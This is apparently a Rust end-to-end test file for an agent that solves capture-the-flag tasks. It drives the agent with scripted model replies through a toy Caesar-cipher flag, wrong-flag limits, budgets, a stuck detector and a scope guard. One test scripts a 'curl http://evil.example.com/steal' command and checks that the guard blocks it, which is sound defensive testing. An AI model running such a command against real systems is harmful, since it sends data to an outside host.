//! End-to-end tests: real agent loop, real LocalExecutor, scripted model.

use ctfa_agent::agent::{Agent, Budget, StopReason};
use ctfa_core::executor::Executor;
use ctfa_dev::local::LocalExecutor;
use ctfa_llm::ScriptedLlm;
use ctfa_core::scope::ScopeGuard;
use ctfa_core::trajectory::{Pricing, Trajectory};
use ctfa_core::verifier::FlagVerifier;
use std::path::Path;

const FLAG: &str = "CTF{caesar_is_not_secure}";

fn run(
    replies: Vec<&str>,
    budget: Budget,
    pricing: Pricing,
    log: Option<&Path>,
) -> ctfa_agent::agent::RunOutcome {
    let mut exec = LocalExecutor::new().unwrap();
    let cipher = tempfile::NamedTempFile::new().unwrap();
    std::fs::write(cipher.path(), "FWI{fdhvdu_lv_qrw_vhfxuh}\n").unwrap();
    exec.put_file(cipher.path(), Some("cipher.txt")).unwrap();

    let mut llm = ScriptedLlm::new(replies);
    let scope = ScopeGuard::default();
    let verifier = FlagVerifier::new(r"CTF\{[^}]+\}", Some(FLAG)).unwrap();
    let mut traj = Trajectory::new(log, pricing).unwrap();
    Agent {
        llm: &mut llm,
        exec: &mut exec,
        scope: &scope,
        verifier: &verifier,
        traj: &mut traj,
        budget,
    }
    .run("Recover the flag from cipher.txt.")
}

#[test]
fn solves_the_toy_task_end_to_end() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("run.jsonl");
    let out = run(
        vec![
            "<bash>cat cipher.txt</bash>",
            "<bash>tr 'D-ZA-Cd-za-c' 'A-Za-z' < cipher.txt</bash>",
            "<flag>CTF{caesar_is_not_secure}</flag>",
        ],
        Budget::default(),
        Pricing {
            input_per_mtok: 1.0,
            output_per_mtok: 1.0,
        },
        Some(&log),
    );
    assert!(out.solved, "{:?}", out.reason);
    assert_eq!(out.flag.as_deref(), Some(FLAG));
    assert_eq!(out.steps, 3);
    assert_eq!(out.commands, 2);
    assert!(out.cost_usd > 0.0);

    // The trajectory log has a line per event and ends with a stop record.
    let text = std::fs::read_to_string(&log).unwrap();
    assert!(text.lines().last().unwrap().contains("\"stop\""));
    assert!(text.contains("caesar") || text.contains("FWI"));
}

#[test]
fn model_output_is_observed_by_the_next_turn() {
    // The command output must reach the model: the decoded flag appears in the log.
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("run.jsonl");
    run(
        vec![
            "<bash>tr 'D-ZA-Cd-za-c' 'A-Za-z' < cipher.txt</bash>",
            "<give_up/>",
        ],
        Budget::default(),
        Pricing::default(),
        Some(&log),
    );
    assert!(std::fs::read_to_string(&log).unwrap().contains(FLAG));
}

#[test]
fn wrong_flags_are_rejected_and_capped() {
    let out = run(
        vec![
            "<flag>CTF{nope}</flag>",
            "<flag>CTF{nah}</flag>",
            "<flag>CTF{still_no}</flag>",
        ],
        Budget::default(),
        Pricing::default(),
        None,
    );
    assert!(!out.solved);
    assert_eq!(out.reason, StopReason::TooManyWrongFlags);
}

#[test]
fn scope_guard_blocks_out_of_scope_commands() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("run.jsonl");
    let out = run(
        vec![
            "<bash>curl http://evil.example.com/steal</bash>",
            "<give_up/>",
        ],
        Budget::default(),
        Pricing::default(),
        Some(&log),
    );
    assert_eq!(out.reason, StopReason::GaveUp);
    let text = std::fs::read_to_string(&log).unwrap();
    assert!(text.contains("\"blocked\""));
    assert!(text.contains("evil.example.com"));
    // Blocked commands never ran, so there is no "command" event.
    assert!(!text.contains("\"kind\":\"command\""));
}

#[test]
fn step_budget_stops_the_run() {
    let out = run(
        vec![
            "<bash>ls</bash>",
            "<bash>pwd</bash>",
            "<bash>date</bash>",
            "<bash>id</bash>",
        ],
        Budget {
            max_steps: 2,
            ..Budget::default()
        },
        Pricing::default(),
        None,
    );
    assert_eq!(out.reason, StopReason::MaxSteps);
    assert_eq!(out.steps, 2);
}

#[test]
fn cost_budget_stops_the_run() {
    let out = run(
        vec!["<bash>ls</bash>", "<bash>pwd</bash>", "<bash>date</bash>"],
        Budget {
            max_cost_usd: 0.000001,
            ..Budget::default()
        },
        Pricing {
            input_per_mtok: 1000.0,
            output_per_mtok: 1000.0,
        },
        None,
    );
    assert_eq!(out.reason, StopReason::MaxCost);
}

#[test]
fn stuck_detector_fires_on_three_identical_commands() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("run.jsonl");
    run(
        vec![
            "<bash>ls</bash>",
            "<bash>ls</bash>",
            "<bash>ls</bash>",
            "<give_up/>",
        ],
        Budget::default(),
        Pricing::default(),
        Some(&log),
    );
    assert!(std::fs::read_to_string(&log).unwrap().contains("\"stuck\""));
}

#[test]
fn exhausted_model_surfaces_as_llm_error_not_a_panic() {
    let out = run(
        vec!["<bash>ls</bash>"],
        Budget::default(),
        Pricing::default(),
        None,
    );
    assert!(matches!(out.reason, StopReason::LlmError(_)));
}
